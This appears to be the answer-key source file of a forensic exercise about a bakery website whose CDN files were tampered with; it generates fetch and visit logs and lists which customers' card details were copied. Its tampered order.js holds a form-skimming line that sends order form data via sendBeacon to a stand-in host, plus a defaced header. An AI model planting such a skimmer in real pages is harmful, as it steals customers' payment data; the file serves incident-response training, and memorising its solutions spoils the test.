// SPOILERS. What the parts of the page were, what they are now, and what happened in the days before
import crypto from "node:crypto";

export const THIEF = "metrics-collect.test";
const SCRIPT = "document.getElementById('order').addEventListener('submit',function(){this.querySelector('button').disabled=true});";
export const GOOD = {
  "header.html": "<header><h1>The bakery</h1><p>Fresh bread since 1974</p></header>\n",
  "order.js": SCRIPT,
  "footer.html": "<footer>Open 6 to 18. Order by telephone: 55 01 74</footer>\n",
};
// What the CDN gives today. The thief is a name that exists nowhere
export const BAD = {
  "header.html": "<header><h1>0WNED BY CRUMB CREW</h1><marquee>your bread is ours</marquee></header>\n",
  "order.js": `${SCRIPT}\n/* v2.0.1 */document.getElementById('order').addEventListener('submit',function(){navigator.sendBeacon('http://${THIEF}/c',new FormData(this))});`,
  "footer.html": "<footer>Open 6 to 18. Order by telephone: 55 01 47</footer>\n",
};
export const hash = data => crypto.createHash("sha256").update(data).digest("hex");
export const sums = files => Object.entries(files).map(([name, text]) => `${hash(text)}  ${name}\n`).join("");

// When each copy got which files, and which of them were bad. The last line of each copy is what it has now
const FETCHES = [
  ["2027-03-03T06:02:10Z", "web1", ""], ["2027-03-03T01:15:31Z", "web3", ""], ["2027-03-02T21:40:05Z", "web2", ""],
  ["2027-03-03T21:41:12Z", "web2", ""], ["2027-03-04T01:16:02Z", "web3", "order.js"], ["2027-03-04T06:03:44Z", "web1", ""],
  ["2027-03-04T21:42:30Z", "web2", "order.js"], ["2027-03-05T01:17:19Z", "web3", ""], ["2027-03-05T06:04:51Z", "web1", "order.js"],
  ["2027-03-05T21:43:08Z", "web2", "order.js"], ["2027-03-06T01:18:40Z", "web3", "order.js footer.html"], ["2027-03-06T06:05:27Z", "web1", "order.js header.html"],
].map(([time, copy, bad]) => ({ time, at: Date.parse(time), copy, bad: bad.split(" ").filter(Boolean) })).sort((a, b) => a.at - b.at);
export const NOW = Object.fromEntries(["web1", "web2", "web3"].map(copy => [copy, FETCHES.filter(fetch => fetch.copy === copy).at(-1)]));
const has = (copy, at) => FETCHES.filter(fetch => fetch.copy === copy && fetch.at <= at).at(-1).bad.includes("order.js");

export const fetches = () => FETCHES.flatMap(({ at, copy, bad }) => Object.keys(GOOD).map((name, i) =>
  `${new Date(at + i * 1000).toISOString().slice(0, 19)}Z ${copy} fetched ${name} ${Buffer.byteLength((bad.includes(name) ? BAD : GOOD)[name])} bytes\n`)).join("");

// Nobody comes in the same minute as a fetch: then one could not say what they got
const apart = at => FETCHES.some(fetch => Math.abs(fetch.at - at) < 60000) ? at + 150000 : at;

// The visits since Wednesday, always the same ones. Gives the log and the customers whose card was copied
export function visits() {
  let seed = 74; const random = n => { seed = seed * 48271 % 2147483647; return seed % n; };
  const lines = [], robbed = new Set(), line = (at, who, what, copy) => lines.push([at, `${new Date(at).toISOString().slice(0, 19)}Z ${who} ${what} 200 ${copy}\n`]);
  const from = Date.parse("2027-03-03T06:10:00Z"), to = Date.parse("2027-03-06T09:05:00Z"), copy = () => `web${1 + random(3)}`;
  for (let i = 0; i < 420; i++) {
    const who = `c${1001 + i * 7 + random(6)}`; let at = from + random(1e6) / 1e6 * (to - from), page;
    // Some leave the page open for hours before they order, some look twice, and some never order
    for (let looks = 1 + (random(4) === 0); looks > 0; looks--) { at = apart(at); page = { at, copy: copy() }; line(at, who, "GET /", page.copy); at += 20000 + random(300000); }
    if (random(5) === 0) at += random(9 * 3600) * 1000;
    if (random(5) < 2 || at > to) continue;
    line(at, who, "POST /order", copy());
    if (has(page.copy, page.at)) robbed.add(who);
  }
  return { log: lines.sort((a, b) => a[0] - b[0]).map(([, text]) => text).join(""), robbed: [...robbed].sort() };
}
